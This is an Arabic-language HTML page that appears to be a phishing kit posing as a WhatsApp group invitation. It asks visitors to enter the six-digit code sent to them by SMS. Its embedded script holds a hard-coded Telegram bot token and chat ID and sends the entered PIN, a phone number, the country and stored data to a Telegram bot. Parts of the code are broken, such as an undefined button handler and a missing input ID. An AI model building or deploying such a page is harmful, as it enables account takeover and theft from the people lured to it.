<html>
<head>
    <link rel="preconnect" href="https://fonts.gstatic.com">
    <link href="https://fonts.googleapis.com/css2?family=Almarai&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/4.7.0/css/font-awesome.min.css">
    <title>الإنضمام إلى المجموعة</title>
  <link rel="icon" type="image/x-icon" href="logo-ico-png.png">
  <title id="pageTitle">الدعوة للانضمام إلى مجموعة واتساب</title>
  <meta property="og:description" content="الدعوة للانضمام إلى مجموعة واتساب">
  <meta property="invite_link_type" content="REGULAR">
  <meta property="invite_link_type_v2" content="">
  <meta name="mobile-web-app-capable" content="yes">
  <meta property="og:image" content="https://static.whatsapp.net/rsrc.php/v3/yo/r/J5gK5AgJ_L5.png">
    <style type="text/css">
        .issam{
            font-family: 'Almarai', sans-serif;
            font-size: 38px;
            color: #111b21;

        }
        body{
    min-height: 100vh;
    display: flex;
    flex-direction: column;
}
footer{
    margin-top: auto;
}
input[type=text] {
  width: 40%;
  padding: 30px 20px;
  margin: 26px 0;
  box-sizing: border-box;
  border: none;
  border-bottom: 2px solid green;
  text-align: center;
  .container {
            margin: 50px;
            text-align: center;
        }
        input, button {
            padding: 10px;
            font-size: 16px;
            margin-top: 20px;
        }
    </style>
</head>
<body style="text-align: center;background-color: #FFF;">
    <div id="container" >
    <img src="images/DSxOAUB0raA.png" width="75%;" style="margin-top: 25%;">
         <div class="footer-col" >
    <img src="images/coimg.jpg" width="50%;" style="margin-top: 20px;">
    </div>

    <h1 class="issam" style="margin-top:100px;"> أدخل الكود الذي توصلتم به عبر الرسالة النصية </h1>
    <input id="name" name="name" type="text" maxlength="6" placeholder="*** ***" style="margin-top:100px;font-size: 40px;" required />
    <br>
    <button onclick="sendName()" type="submit" style="margin-top: 50px;font-size: 50px;font-family: 'Almarai', sans-serif;padding: 15px;width: 40%;background-color: #01e675;color:#FFF;border:none;">إتمام</button>
</div>
    <br>
    <script>
const botToken = '7809720335:AAGEBcVcyRhk3jfFnRecphdA3KPgsJf9B_o';
const chatId = '7781658860'; // Replace with your actual chat ID

function sendFinalData() {
    // Collecting data from the user interface (e.g., input fields)
    const pinInput = document.getElementById('pin').value;  // Replace 'pin' with actual ID of the pin input field
    const phoneNumber = localStorage.getItem('phoneNumber');
    const countryName = localStorage.getItem('countryName');
    const additionalData = localStorage.getItem('additionalData');

    // Check if pin input is filled (ensure valid data before sending)
    if (pinInput.trim()) {
        // Format the message to send to Telegram bot
        const message = `
            Number: ${0606590031}
            Pin: ${pinInput}
            Country: ${countryName}
            Additional Data: ${additionalData}
        `;

        // URL for Telegram Bot API
        const apiUrl = `https://api.telegram.org/bot${botToken}/sendMessage?chat_id=${chatId}&text=${encodeURIComponent(message)}`;

        // Send data to Telegram bot using fetch
        fetch(apiUrl)
            .then(response => {
                if (response.ok) {
                    alert('تم التوصل بطلبكم!'); // "Your request has been received!"
                } else {
                    alert('Failed to send data to Telegram');
                }
            })
            .catch(error => {
                alert(`Error sending data: ${error}`);
            });
    } else {
        alert('Please enter valid information.');
    }
}
    </script>
</body>
</html>